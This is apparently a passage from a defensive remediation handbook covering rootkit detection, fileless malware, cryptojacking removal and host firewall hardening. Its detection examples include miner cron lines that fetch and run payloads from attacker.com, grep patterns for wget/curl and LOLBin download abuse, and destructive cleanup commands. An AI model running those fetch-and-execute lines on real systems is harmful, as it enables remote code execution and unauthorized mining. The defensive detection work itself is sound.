# LD_PRELOAD rootkits inject a malicious library that intercepts syscalls

# Check for preload entries
cat /etc/ld.so.preload            # should be empty on a clean system

# Check environment
env | grep -i "ld_preload\|ld_library"

# Check all process environments for LD_PRELOAD
for pid in /proc/[0-9]*/environ; do
  if strings "$pid" 2>/dev/null | grep -q LD_PRELOAD; then
    echo "SUSPICIOUS LD_PRELOAD in: $pid"
    strings "$pid" | grep LD_PRELOAD
  fi
done

# Detect library interposition
strace ls 2>&1 | grep "open\|access" | grep "\.so"
# Compare loaded libraries: an unexpected .so in the trace = injection

# Check dynamic linker for modifications
md5sum /lib/x86_64-linux-gnu/ld-*.so     # compare against known-good
dpkg -V libc6 2>/dev/null                 # verify glibc files (Debian)
rpm -V glibc 2>/dev/null                  # verify glibc (RHEL)
```

**Windows — GMER**

```
# GMER: specialized Windows rootkit scanner
# Download: http://www.gmer.net/

# What GMER detects:
# - Hidden processes and threads
# - Hidden registry keys
# - Hidden files and streams
# - SSDT (System Service Descriptor Table) hooks
# - IAT (Import Address Table) hooks
# - Hidden modules (kernel rootkits)
# - Disk sectors (bootkit detection)

# Run GMER as Administrator
# Red highlighted entries = GMER suspects rootkit activity
# Scan → Services → Drivers → Processes → Files → Registry → Rootkit/Malware

# GMER fix functionality — use with caution
# "Delete" on a kernel module is irreversible — image the disk first
```

**Windows — Sysinternals RootkitRevealer**

```
# Download: https://learn.microsoft.com/en-us/sysinternals/downloads/rootkit-revealer
# Compares two views of registry and filesystem:
# - Raw disk/registry access (attacker cannot intercept)
# - Standard API calls (which rootkit may have hooked)
# Discrepancies = hidden entries

# Run as Administrator
RootkitRevealer.exe /accepteula -a  # automated mode, log output
# Look for: "Hidden from Windows API" — confirmed rootkit hiding

# PowerShell alternative — compare directory listing methods
# Standard API:
(Get-ChildItem C:\Windows\System32).Count
# vs WMI (different API surface):
(Get-WmiObject CIM_DataFile -Filter "Drive='C:' AND Path='\\Windows\\System32\\'").Count
# Significant discrepancy = hidden files
```

**Bootkit detection:**

```
# Windows — check MBR integrity
# bootrec.exe tools (run from Windows Recovery Environment):
bootrec /scanos       # scan for Windows installations
bootrec /fixmbr       # write clean MBR (destroys attacker's bootkit MBR)
bootrec /fixboot      # write clean boot sector
bootrec /rebuildbcd   # rebuild BCD store

# IMPORTANT: bootrec /fixmbr destroys forensic evidence
# Image the disk before running this

# Check Secure Boot status (prevents bootkits on UEFI systems)
Confirm-SecureBootUEFI   # returns True if Secure Boot enabled

# Linux — check GRUB integrity
grub-install --recheck /dev/sda     # verify and reinstall GRUB if needed
sha256sum /boot/grub/grub.cfg       # compare against known-good hash
```

**When to trust the OS vs boot from external media:**

| Situation | Trust OS? | Action |
|-----------|-----------|--------|
| Suspected userland rootkit | Maybe | Run chkrootkit/rkhunter, cross-validate with process comparison |
| Suspected kernel rootkit | No | Boot from live USB/CD for analysis |
| Suspected bootkit | No | Boot from Windows RE or live Linux, wipe MBR |
| Any confirmed rootkit | No | Full OS reinstall after forensic imaging |
| Need forensic evidence | No | Boot from external media, never write to suspect disk |

**Nuclear option triggers — when to reinstall the OS:**

Reinstall (do not attempt to clean) when any of the following are confirmed:
- Kernel module rootkit detected
- Bootkit (MBR/VBR infection) detected
- SSDT hooks found and cannot be removed safely
- System binary hashes do not match package manager records and cannot be repaired
- Attacker had root/SYSTEM access for an unknown period — scope of infection cannot be determined
- Multiple malware families detected (indicates extended dwell time)

```bash
# Linux — verify all installed package files are unmodified
# Debian/Ubuntu:
dpkg -V 2>/dev/null | grep "^\.\." | grep -v "^...5..."
# Columns: 5 = MD5 mismatch, c = config file (expected to differ)

# RHEL/CentOS:
rpm -Va 2>/dev/null | grep "^..5" | grep -v " c "
# Any non-config file with MD5 mismatch = attacker modified system binary
```

### Remediation

**Userland rootkit removal (Linux):**

```bash
# 1. Clear LD_PRELOAD
> /etc/ld.so.preload
ldconfig

# 2. Remove malicious module if loaded
rmmod <suspicious_module>           # unload kernel module
# If it refuses to unload:
lsmod | grep <module>               # confirm loaded
echo 1 > /proc/sys/kernel/modules_disabled    # disable all module loading (extreme)

# 3. Restore modified binaries
apt --reinstall install coreutils procps net-tools    # Debian
rpm -Uvh --force coreutils procps-ng net-tools        # RHEL

# 4. Rebuild initramfs (may contain rootkit)
update-initramfs -u                 # Debian/Ubuntu
dracut --force                      # RHEL/CentOS
```

**Bootkit removal (Windows):**

```
# Boot from Windows Installation Media → Repair your computer → Command Prompt

# Fix MBR
bootrec /fixmbr

# Fix boot sector
bootrec /fixboot

# Rebuild BCD
bootrec /rebuildbcd

# If system still compromised after bootrec, wipe partition table:
# diskpart → select disk 0 → clean → create partition primary → format
# Then reinstall Windows from known-good media
```

### Verification

```bash
# Linux — post-remediation verification
chkrootkit -q                       # should be clean
rkhunter --check --rwo              # should report no warnings
cat /etc/ld.so.preload              # should be empty
lsmod | wc -l                       # count loaded modules, compare to baseline
# Compare /proc vs ps output — should match
diff <(ls /proc | grep -E '^[0-9]+$' | sort -n) <(ps aux | awk 'NR>1{print $2}' | sort -n)
```

```
# Windows — post-remediation verification
# Run GMER — should show no red entries
# Run RootkitRevealer — should show no hidden items
# Check Secure Boot: Confirm-SecureBootUEFI → True
```

### Tools

- **chkrootkit** — http://www.chkrootkit.org/ — Linux userland rootkit scanner
- **rkhunter** — http://rkhunter.sourceforge.net/ — Linux rootkit hunter with binary hash comparison
- **GMER** — http://www.gmer.net/ — Windows kernel rootkit and hook detection
- **Sysinternals RootkitRevealer** — Windows API vs raw disk comparison
- **Sysinternals Process Explorer** — highlights suspicious process characteristics
- **Volatility** — memory forensics framework, detects hidden processes from memory dump
- **Tsurugi Linux** — live forensic Linux distro for offline analysis — https://tsurugi-linux.org/
- **SIFT Workstation** — SANS forensic distro with all tools pre-installed

---

## 62. Fileless Malware and Memory-Resident Threats

### What it is
Fileless malware executes entirely in memory, leaving no binary on disk to detect, quarantine, or hash. Instead of dropping an .exe, the attacker abuses legitimate built-in tools: PowerShell, WMI, the Windows Script Host, or OS-native executables (LOLBins — Living off the Land Binaries). Payloads are stored in the registry, WMI subscriptions, or in memory only, and execute via reflective DLL injection, process hollowing, or in-memory shellcode. Detection based on file scanning (antivirus) fails entirely. Detection requires behavioral monitoring, memory analysis, and logging of script interpreter activity.

### Impact
Bypasses traditional AV and endpoint detection tools that rely on file signatures. Evades detection by security analysts looking for dropped malware. PowerShell-based payloads can download and execute arbitrary code in memory. Process injection allows attacker code to run inside trusted processes (explorer.exe, svchost.exe), masking network connections and system calls. Can persist indefinitely via WMI subscriptions or registry-resident payloads that survive reboots without touching disk.

### Detection

**PowerShell-based malware — enable full logging**

```
# Enable PowerShell Transcription (logs all commands run)
# Group Policy: Computer Config → Admin Templates → Windows Components → PowerShell
# Or via registry:
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription" /v EnableTranscripting /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription" /v OutputDirectory /t REG_SZ /d "C:\PSLogs" /f

# Enable Script Block Logging (logs all script blocks including obfuscated ones)
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f

# Enable Module Logging (logs pipeline execution)
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" /v EnableModuleLogging /t REG_DWORD /d 1 /f

# Script block logs appear in Windows Event Log:
# Applications and Services Logs → Microsoft → Windows → PowerShell → Operational
# Event ID 4104 = script block execution (includes de-obfuscated content)
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -FilterXPath "*[System[EventID=4104]]" |
  Select -First 20 | Format-List TimeCreated, Message
```

**AMSI (Antimalware Scan Interface)**

```
# AMSI provides real-time inspection of PowerShell, VBScript, JScript content
# to AV vendors BEFORE execution. Attackers bypass AMSI by patching it in memory.

# Check if AMSI is functioning (should produce an error on malicious strings)
# This tests AMSI without triggering real AV:
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils') | Format-List *
# If AMSI is bypassed, this command may fail silently or return unusual results

# Detect AMSI bypass attempts in PowerShell logs (Event ID 4104)
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" |
  Where-Object {$_.Message -match "AmsiUtils\|amsiInitFailed\|amsiContext"} |
  Select TimeCreated, Message

# Windows Defender AMSI logging (Event ID 1116, 1117 in Windows Defender log)
Get-WinEvent -LogName "Microsoft-Windows-Windows Defender/Operational" |
  Where-Object {$_.Id -in 1116, 1117} | Select -First 10 | Format-List
```

**Constrained Language Mode**

```
# PowerShell Constrained Language Mode blocks advanced attacks (COM objects, .NET types, etc.)
# Check current mode:
$ExecutionContext.SessionState.LanguageMode

# Enforce CLM via WDAC (Windows Defender Application Control)
# Create WDAC policy:
New-CIPolicy -Level Publisher -FilePath C:\policy\DefaultPolicy.xml -UserPEs -Fallback Hash
ConvertFrom-CIPolicy C:\policy\DefaultPolicy.xml C:\policy\DefaultPolicy.bin
# Deploy via Group Policy: Computer Config → Admin Templates → System → Device Guard

# CLM blocks: COM object creation, .NET type casting, PowerShell classes
# This stops most PowerShell-based fileless malware cold
```

**Process Injection Detection**

```
# Sysinternals Process Explorer — injected DLL detection
# View → Lower Pane View → DLLs
# Purple-highlighted DLLs = packed/suspicious
# Look for DLLs with:
#   - No path (memory-only)
#   - Path in temp directories
#   - No version information
#   - Path that doesn't match the module name

# PowerShell — find suspicious DLLs in processes
Get-Process | ForEach-Object {
  $proc = $_
  $proc.Modules | Where-Object {
    $_.FileName -match "Temp|AppData|Public" -or
    $_.FileName -eq ""
  } | Select-Object @{N='Process';E={$proc.Name}},
    @{N='PID';E={$proc.Id}}, FileName, ModuleName
} | Where-Object {$_.FileName -ne $null}

# Detect process hollowing indicators
# Hollowed process: starts legitimate, memory replaced with malicious code
# Indicator: process path doesn't match actual memory content
# Tool: Sysinternals Process Explorer → check if image path on disk matches loaded image
```

**Volatility — Memory Forensics**

```bash
# Volatility 3 (Python) — analyze memory dump for injected code
pip install volatility3

# Capture memory dump first (Windows)
# Sysinternals NotMyFault or WinPmem:
winpmem_mini_x64.exe C:\ir\memory.raw

# Linux memory capture:
sudo insmod lime.ko "path=/tmp/memory.lime format=lime"
# LiME: https://github.com/504ensicsLabs/LiME

# Volatility analysis
vol -f memory.raw windows.pslist          # process list from memory (harder to fake than OS API)
vol -f memory.raw windows.pstree         # process tree
vol -f memory.raw windows.malfind        # find injected code (executable + non-disk-backed memory)
vol -f memory.raw windows.dlllist        # DLLs per process
vol -f memory.raw windows.netscan        # network connections from memory
vol -f memory.raw windows.cmdline        # command lines (captures fileless commands)
vol -f memory.raw windows.dumpfiles --pid <suspicious_pid>  # extract injected code from memory

# Linux memory analysis
vol -f memory.lime linux.pslist
vol -f memory.lime linux.netstat
vol -f memory.lime linux.bash            # bash history from memory
```

**LOLBins (Living off the Land Binaries) — Detection and Blocking**

Common LOLBins abused by fileless malware:

```
# mshta.exe — executes HTA files and remote scripts
# Block: remove or rename if not needed
# Detect:
Get-WinEvent -LogName Security -FilterXPath "*[System[EventID=4688]]" |
  Where-Object {$_.Message -match "mshta"} | Select TimeCreated, Message

# regsvr32.exe — registers COM objects, can load remote DLLs (Squiblydoo technique)
# Detect: regsvr32 /s /n /u /i:http:// = remote code execution
Get-WinEvent -LogName Security -FilterXPath "*[System[EventID=4688]]" |
  Where-Object {$_.Message -match "regsvr32.*http"} | Select TimeCreated, Message

# certutil.exe — designed for certificate management, abused to download files and decode base64
# Detect: certutil -urlcache -f http:// = downloading payload
# certutil -decode = decoding base64 payload
Get-WinEvent -LogName Security -FilterXPath "*[System[EventID=4688]]" |
  Where-Object {$_.Message -match "certutil.*urlcache\|certutil.*decode"} | Select TimeCreated, Message

# wscript.exe / cscript.exe — Windows Script Host, runs VBScript/JScript
# rundll32.exe — legitimate DLL loader, abused to execute malicious DLLs
# powershell.exe -EncodedCommand — base64-encoded command (always suspicious)
# wmic.exe — process execution, lateral movement
# bitsadmin.exe — BITS file transfer, used to download payloads
```

**AppLocker and WDAC — Block LOLBin Abuse**

```
# AppLocker — block specific LOLBins or restrict to admin-only
# Requires Enterprise or Education edition

# Via PowerShell:
# Create AppLocker policy to deny mshta.exe for standard users
$policy = Get-AppLockerPolicy -Effective
# Edit via GUI: secpol.msc → Application Control Policies → AppLocker

# Key AppLocker rules to implement:
# 1. Executable rules: default allow Publisher rules for signed software
# 2. Script rules: deny .vbs, .js execution from user-writable locations
# 3. DLL rules: allow only signed DLLs (performance impact — test first)

# WDAC (Windows Defender Application Control) — stronger than AppLocker
# Enforces kernel-level: cannot be bypassed by admin without policy change
# Create base policy:
New-CIPolicy -Level Publisher -FilePath C:\wdac\policy.xml -UserPEs
# Add deny rule for mshta:
$policy = Get-Content C:\wdac\policy.xml
# Use WDAC Wizard: https://learn.microsoft.com/en-us/windows/security/application-security/application-control/wdac-wizard

# Block certutil download abuse via WDAC:
# Create a FilePathRule blocking certutil.exe from accessing network
# Or: set WDAC to audit mode first — log all violations before enforcing

# Enable Process Creation Auditing (required for LOLBin detection)
auditpol /set /subcategory:"Process Creation" /success:enable /failure:enable
# This enables Event ID 4688 with full command line logging
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled /t REG_DWORD /d 1 /f
```

### Verification

```
# Confirm PowerShell logging active
Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
# EnableScriptBlockLogging should = 1

# Confirm CLM enforced
# In a standard PowerShell session:
$ExecutionContext.SessionState.LanguageMode    # should return "ConstrainedLanguage"

# Confirm AppLocker/WDAC active
Get-AppLockerPolicy -Effective | Format-List
Get-CimInstance -ClassName Win32_DeviceGuard | Select-Object *

# Test LOLBin blocking (safe test):
# Attempt to run mshta from a standard user account — should be blocked
# Check AppLocker event log:
Get-WinEvent -LogName "Microsoft-Windows-AppLocker/EXE and DLL" | Select -First 10
```

### Tools

- **Volatility 3** — https://github.com/volatilityfoundation/volatility3 — memory forensics
- **Sysinternals Process Explorer** — DLL injection detection
- **WinPmem** — https://github.com/Velocidex/WinPmem — Windows memory acquisition
- **LiME** — https://github.com/504ensicsLabs/LiME — Linux memory acquisition
- **WDAC Wizard** — https://learn.microsoft.com/en-us/windows/security/application-security/application-control/wdac-wizard
- **Sysmon** — https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon — detailed process/network/registry event logging
- **LOLBins reference** — https://lolbas-project.github.io/ — full list of abusable Windows binaries
- **Elastic Detection Rules** — https://github.com/elastic/detection-rules — community detection rules for LOLBin abuse

---

## 63. Cryptojacking Detection and Removal

### What it is
Cryptojacking is the unauthorized use of a victim's compute resources to mine cryptocurrency, primarily Monero (XMR) due to its CPU-friendly algorithm (RandomX) and resistance to blockchain analysis. Attackers compromise servers, cloud instances, and workstations and deploy miners that consume CPU, GPU, memory, and network bandwidth. Delivery vectors include: exploiting web application vulnerabilities (unpatched CMS, RCE), container escapes, supply chain compromise, cloud credential theft, and exposed APIs (Docker daemon, Kubernetes dashboard, Redis without auth). Cloud cryptojacking is particularly damaging due to the victim paying cloud compute bills for the attacker's profit.

### Impact
Severe CPU/GPU degradation (often 80-100% sustained utilization), causing application performance collapse. Dramatically increased cloud billing (a single compromised large EC2 instance can generate thousands of dollars in bills per month). Increased power costs on physical hardware. Potential hardware damage from sustained thermal load. Network bandwidth consumption from mining pool communications. The compromised system also represents a foothold for further exploitation — cryptomining access implies the same access vector can deliver ransomware or data exfiltration payloads.

### Detection

**CPU/GPU usage indicators:**

```
# Windows — identify high CPU processes
# Task Manager → Performance tab → CPU
# Or command line:
Get-Process | Sort CPU -Descending | Select -First 15 |
  Format-Table Name, Id, CPU, WorkingSet, Path -AutoSize

# PowerShell — processes using >80% CPU for extended period
Get-Counter "\Processor(_Total)\% Processor Time" -SampleInterval 5 -MaxSamples 12 |
  Select -ExpandProperty CounterSamples | Measure-Object CookedValue -Average
```

```bash
# Linux — CPU usage analysis
top -b -n 1 | head -25            # snapshot
htop                               # interactive (install: apt install htop)

# Find processes using >80% CPU
ps aux --sort=-%cpu | head -20

# Sustained high load indicator
uptime                             # load averages — crypto miners cause sustained 1+ per CPU core
cat /proc/loadavg                  # same data

# GPU mining (requires nvidia-smi)
nvidia-smi                         # shows GPU utilization, process list
nvidia-smi dmon -s u               # continuous GPU usage monitoring
watch -n 1 nvidia-smi             # refresh every second
```

**Process name masquerading:**

Cryptominer processes masquerade as system processes to avoid detection. Common disguises:

```bash
# Legitimate-sounding names used by miners:
# kworker, kthreadd, sshd, systemd-* (Linux system process names)
# svchost, lsass, csrss (Windows system process names)
# java, python, node (developer tools)

# Detect: legitimate kworker processes have no command line
# A kworker with a command line = impostor
for pid in /proc/[0-9]*/; do
  name=$(cat ${pid}status 2>/dev/null | grep "^Name:" | awk '{print $2}')
  cmdline=$(cat ${pid}cmdline 2>/dev/null | tr '\0' ' ')
  if [[ "$name" =~ ^kworker|kthread|ksoftirqd$ ]] && [ -n "$cmdline" ]; then
    echo "SUSPICIOUS: $name (PID $(basename $pid)) has cmdline: $cmdline"
  fi
done

# Windows — check process paths for svchost imposters
Get-Process svchost | Select Id, Path |
  Where-Object {$_.Path -ne "C:\Windows\System32\svchost.exe"}
```

**Network indicators — mining pool connections:**

```bash
# Mining pools use specific ports: 3333, 4444, 5555, 7777, 8888, 14444, 45560
# Protocol: Stratum (JSON over TCP)

# Linux
ss -tulnp | grep -E ":3333|:4444|:5555|:7777|:8888|:14444|:45560"
netstat -tulnp | grep -E "3333|4444|5555|7777|8888|14444"

# Check DNS for mining pool domains
cat /var/log/syslog | grep -iE "pool\|mining|monero|xmr|nicehash|coinhive"
journalctl | grep -iE "pool\.|minexmr|xmrig|supportxmr|nanopool"

# Windows — check connections to known mining pools
netstat -ano | findstr "3333 4444 5555 7777 14444"
Get-NetTCPConnection | Where-Object {$_.RemotePort -in 3333,4444,5555,7777,8888,14444,45560}

# Capture and inspect traffic on suspicious ports
# tcpdump (Linux):
tcpdump -n -A port 3333 or port 4444 or port 5555    # Stratum protocol is readable text
# Look for: {"method":"mining.subscribe" — confirms mining pool connection
```

**Cron-based miner persistence:**

```bash
# Cryptominers frequently persist via cron — check all cron locations
crontab -l                        # current user
sudo crontab -l                   # root
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.hourly/ /etc/cron.daily/

# Common miner cron patterns:
# */10 * * * * wget -q http://attacker.com/miner -O /tmp/.x; chmod +x /tmp/.x; /tmp/.x
# @reboot curl http://attacker.com/setup.sh | bash

# Check for cron entries with wget/curl to external IPs
crontab -l | grep -iE "wget|curl|http|bash|sh -c"
cat /etc/cron.d/* 2>/dev/null | grep -iE "wget|curl|http"

# Check for hidden files (miners often use dotfiles in /tmp)
ls -la /tmp/
ls -la /var/tmp/
find /tmp /var/tmp -name ".*" -type f 2>/dev/null
find /tmp /var/tmp -newer /tmp/marker -executable 2>/dev/null
```

**Cloud cryptojacking — unauthorized instances:**

```bash
# AWS — check for unauthorized EC2 instances
aws ec2 describe-instances --query 'Reservations[*].Instances[*].[InstanceId,InstanceType,LaunchTime,State.Name,Tags]' --output table

# Check for unexpected instance types (GPU instances = g4dn, p3, p4 = high crypto mining value)
aws ec2 describe-instances --query 'Reservations[*].Instances[*].[InstanceId,InstanceType]' --output text |
  grep -iE "g4dn|p3|p4|c5|m5.16|m5.24"

# Check CloudTrail for unauthorized API calls (attacker running instances)
aws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=RunInstances \
  --start-time $(date -u -d '7 days ago' +%Y-%m-%dT%H:%M:%SZ) --output table

# GCP — check for unauthorized instances
gcloud compute instances list --format="table(name,zone,machineType,status,createTime)"

# Check for high GPU machine types:
gcloud compute instances list --filter="machineType:(a2-highgpu OR n1-standard) AND status=RUNNING"

# Azure — check for unauthorized VMs
az vm list --query "[*].{Name:name,Size:hardwareProfile.vmSize,Status:provisioningState}" -o table

# Check billing anomalies (most critical early indicator):
# AWS Cost Explorer → enable "Daily" view → look for sudden compute cost spikes
# GCP Billing → Cost breakdown → Compute Engine

# Restrict instance creation to specific regions/types via IAM:
# AWS: Create SCP denying RunInstances for GPU instance types
# GCP: Organization Policy → Compute Engine → Restrict VM Instance Types
```

### Remediation

**Kill the miner process:**

```bash
# Linux
# Find the miner PID from CPU analysis above
kill -9 <MINER_PID>

# If it respawns immediately — find and kill the parent first
ps -o ppid= -p <MINER_PID>       # get parent PID
kill -9 <PARENT_PID>
kill -9 <MINER_PID>

# Common miner binaries to look for and remove:
find / -name "xmrig" -o -name "minerd" -o -name "cpuminer" -o -name "ethminer" \
  -o -name "kswapd0" -o -name "kthrotld" 2>/dev/null
# Note: kswapd0 and kthrotld are common miner disguise names — legitimate kernel threads
# are at /proc/1/exe pointing to [kernel], not a real binary on disk
```

```
# Windows
# Identify miner PID from Task Manager / Process Explorer
Stop-Process -Id <MINER_PID> -Force

# Common miner file locations to check:
dir "%TEMP%\*" /b | findstr /i "miner\|xmrig\|cpu\|gpu"
dir "%APPDATA%\*" /b /s | findstr /i "miner\|xmrig"
```

**Remove persistence:**

```bash
# Linux — clean all persistence mechanisms
# 1. Remove cron entries
crontab -r                         # remove entire crontab (verify it's all malicious first)
# OR edit specifically:
crontab -e                         # remove malicious lines only

# 2. Remove system cron
rm -f /etc/cron.d/malicious_job
# Edit /etc/crontab to remove malicious entries

# 3. Remove systemd service
systemctl stop miner.service
systemctl disable miner.service
rm /etc/systemd/system/miner.service
systemctl daemon-reload

# 4. Remove init script
rm /etc/init.d/malicious
update-rc.d malicious remove

# 5. Remove profile persistence
# Check ~/.bashrc, ~/.bash_profile, /etc/profile.d/ for download/execute lines
grep -n "wget\|curl\|http" ~/.bashrc ~/.bash_profile /etc/profile.d/*.sh 2>/dev/null

# 6. Remove SSH authorized_keys backdoor (attacker added their key)
cat ~/.ssh/authorized_keys         # review and remove attacker key
# Also check /root/.ssh/authorized_keys

# 7. Delete miner binary and supporting files
rm -f /tmp/.x /tmp/.miner /var/tmp/kworker
find /tmp /var/tmp -name ".*" -delete      # remove hidden files
```

```
# Windows — clean persistence
# Remove scheduled task
Unregister-ScheduledTask -TaskName "<MinerTask>" -Confirm:$false

# Remove registry run key
Remove-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "Miner"

# Remove the binary
Remove-Item "C:\Users\<user>\AppData\Roaming\miner.exe" -Force
```

**Cloud cryptojacking remediation:**

```bash
# AWS — immediately terminate unauthorized instances
aws ec2 terminate-instances --instance-ids i-XXXXXXXXXXXXXXXXX

# Rotate compromised credentials immediately
aws iam delete-access-key --access-key-id AKIAXXXXXXXXXXXXXXXX --user-name <user>
aws iam create-access-key --user-name <user>    # issue new key

# Revoke all active sessions for compromised role
aws iam list-role-policies --role-name <compromised_role>
# Attach an explicit deny policy to invalidate sessions:
aws iam put-role-policy --role-name <compromised_role> \
  --policy-name EMERGENCY_REVOKE \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Deny","Action":"*","Resource":"*"}]}'

# Enable AWS GuardDuty for automatic cryptomining detection:
aws guardduty create-detector --enable
# GuardDuty: Finding type CryptoCurrency:EC2/BitcoinTool.B = confirmed miner

# Set billing alerts to catch future unauthorized spending:
aws cloudwatch put-metric-alarm --alarm-name HighBillingAlert \
  --alarm-description "Alert if estimated charges exceed $100" \
  --metric-name EstimatedCharges --namespace AWS/Billing \
  --statistic Maximum --period 86400 --threshold 100 \
  --comparison-operator GreaterThanThreshold \
  --evaluation-periods 1 --alarm-actions <SNS_TOPIC_ARN>
```

**Block mining pool network access:**

```bash
# Linux — iptables block to known mining pool ports
iptables -A OUTPUT -p tcp --dport 3333 -j DROP
iptables -A OUTPUT -p tcp --dport 4444 -j DROP
iptables -A OUTPUT -p tcp --dport 5555 -j DROP
iptables -A OUTPUT -p tcp --dport 14444 -j DROP
iptables-save > /etc/iptables/rules.v4

# DNS-based blocking (Pi-hole or /etc/hosts):
# Add known mining pool domains:
echo "0.0.0.0 pool.supportxmr.com" >> /etc/hosts
echo "0.0.0.0 xmr.pool.minergate.com" >> /etc/hosts
echo "0.0.0.0 xmr.nanopool.org" >> /etc/hosts
echo "0.0.0.0 mine.c3pool.com" >> /etc/hosts

# Windows — Windows Firewall block
New-NetFirewallRule -DisplayName "Block Mining Pools" -Direction Outbound -Protocol TCP \
  -RemotePort 3333,4444,5555,7777,8888,14444,45560 -Action Block
```

### Verification

```bash
# Confirm miner process no longer running
ps aux --sort=-%cpu | head -10    # CPU should be near idle
top -b -n 3 | grep "Cpu(s)"      # %us should drop significantly

# Confirm no mining pool connections
ss -tulnp | grep -E ":3333|:4444|:5555|:14444"  # should return nothing
netstat -tulnp | grep -E "3333|4444|5555"

# Confirm no cron persistence
crontab -l
cat /etc/cron.d/*

# Confirm load average returned to baseline
uptime

# Monitor for 30 minutes — if CPU spikes again, miner is respawning
# Check: cron, systemd timer, init script, profile script — attacker may have multiple persistence mechanisms
watch -n 30 'ps aux --sort=-%cpu | head -5'
```

```
# Windows
Get-Process | Sort CPU -Descending | Select -First 5 | Format-Table Name, Id, CPU, Path
Get-NetTCPConnection | Where-Object {$_.RemotePort -in 3333,4444,5555,14444}  # should be empty
```

### Tools

- **top / htop** — Linux CPU monitoring
- **nvidia-smi** — GPU monitoring and process identification
- **Sysinternals Process Explorer** — Windows CPU and process analysis
- **tcpdump / Wireshark** — capture and inspect Stratum protocol communications
- **AWS GuardDuty** — automated cryptomining detection on AWS (finding: CryptoCurrency:EC2/BitcoinTool)
- **GCP Security Command Center** — cloud threat detection
- **Loki IOC Scanner** — https://github.com/Neo23x0/Loki — scans for known miner binaries by hash
- **XMRig signatures** — https://github.com/xmrig/xmrig (reference the legitimate project to identify forks)
- **MinerBlock browser extension** — client-side browser mining block
- **Pi-hole** — DNS-level mining pool domain blocking for networks

---

*End of Addendum — Sections 58–63*

---

## Integration Note

These sections slot into the Remediation Handbook after Section 47 (Incident Response). Recommended Table of Contents update (section numbers shifted by the insertion of Section 57):

```
**Malware & Incident Response**
58. Ransomware Response and Recovery
59. Malware Triage and Removal (General)
60. Trojan and RAT Removal
61. Rootkit Detection and Removal
62. Fileless Malware and Memory-Resident Threats
63. Cryptojacking Detection and Removal
```

**Cross-references from existing sections:**
- Section 47 (Incident Response) → reference Section 58 for ransomware-specific IR workflow
- Section 31 (Open Ports and Services) → reference Section 63 for unauthorized miners on exposed services
- Section 44 (Container Security) → reference Section 63 for container escape → cryptojacking path
- Section 45 (CI/CD Pipeline Security) → reference Section 62 for LOLBin/fileless threats in CI pipelines

---
# Remediation Handbook — Addendum: Defensive Infrastructure
## Sections 64–70: Network-Level Defenses

**Addendum Status:** v1.0
**Covers:** Firewall hardening, WAF, IDS/IPS, network segmentation, VPN hardening, DDoS mitigation, WiFi enterprise security

> These sections cover the defensive infrastructure layer. Per-vulnerability fixes are necessary but insufficient. Without this layer, attackers who bypass a single application control reach the full attack surface. Build this layer first on any production system.

---

## TABLE OF CONTENTS (Addendum)

63. Firewall Hardening (Host-Based)
64. Web Application Firewall (WAF) Deployment
65. IDS/IPS Deployment (Suricata)
66. Network Segmentation and VLAN Implementation
67. VPN and Remote Access Hardening
68. DDoS Mitigation
69. WiFi Security (Enterprise)

---

## 64. Firewall Hardening (Host-Based)

### What it is
A host-based firewall enforces packet-level access control at the operating system network stack, independent of any network perimeter device. On Linux this is implemented via `iptables` (legacy, still common) or `nftables` (modern replacement, kernel 3.13+). On Ubuntu/Debian, `ufw` is a frontend over iptables. On Windows, Windows Defender Firewall provides equivalent functionality via GUI, `netsh`, or PowerShell. Host-based firewall hardening means setting a default DENY posture on all chains, explicitly allowing only required traffic, enabling stateful connection tracking so only established sessions receive responses, logging dropped packets for forensics, and rate-limiting abuse vectors like SSH brute force. Without this, any service bound to a network interface — even accidentally — is reachable by anyone who can route to the host.

### Impact
Without a hardened host firewall: development services exposed to the internet (Redis, Elasticsearch, MongoDB default on 0.0.0.0), lateral movement between compromised hosts in the same network, no record of connection attempts, SSH brute force unlimited rate, services binding to unintended interfaces after software updates go undetected.

### Detection

**Linux — audit current state:**
```bash
# iptables: show all rules with packet counters
iptables -nvL --line-numbers

# Check default policies — look for ACCEPT on INPUT/FORWARD
iptables -nvL | grep "Chain INPUT\|Chain FORWARD\|Chain OUTPUT"

# nftables: show ruleset
nft list ruleset

# UFW status
ufw status verbose

# Identify what's actually listening (compare against what firewall allows)
ss -tlnp          # TCP listeners with process name
ss -ulnp          # UDP listeners
netstat -tlnp     # alternative if ss unavailable
```

**Windows — audit current state:**
```powershell
# Get all enabled inbound rules
Get-NetFirewallRule -Direction Inbound -Enabled True |
    Select-Object DisplayName, Action, Profile | Format-Table -AutoSize

# Find rules allowing all inbound (Action=Allow, RemoteAddress=Any)
Get-NetFirewallRule -Direction Inbound -Enabled True -Action Allow |
    Where-Object { $_.RemoteAddress -eq 'Any' } |
    Select-Object DisplayName, Profile | Format-Table

# Check current profile (Domain/Private/Public)
Get-NetConnectionProfile

# Show firewall profile defaults
Get-NetFirewallProfile | Select-Object Name, DefaultInboundAction, DefaultOutboundAction
```

### Remediation

#### Linux — iptables (direct, persistent)

```bash
# Flush existing rules
iptables -F
iptables -X
iptables -Z

# Set default DENY on INPUT and FORWARD, ALLOW on OUTPUT
iptables -P INPUT DROP
iptables -P FORWARD DROP
iptables -P OUTPUT ACCEPT

# Allow loopback (required — breaks many services if missing)
iptables -A INPUT -i lo -j ACCEPT
iptables -A OUTPUT -o lo -j ACCEPT

# Stateful connection tracking — allow established/related traffic
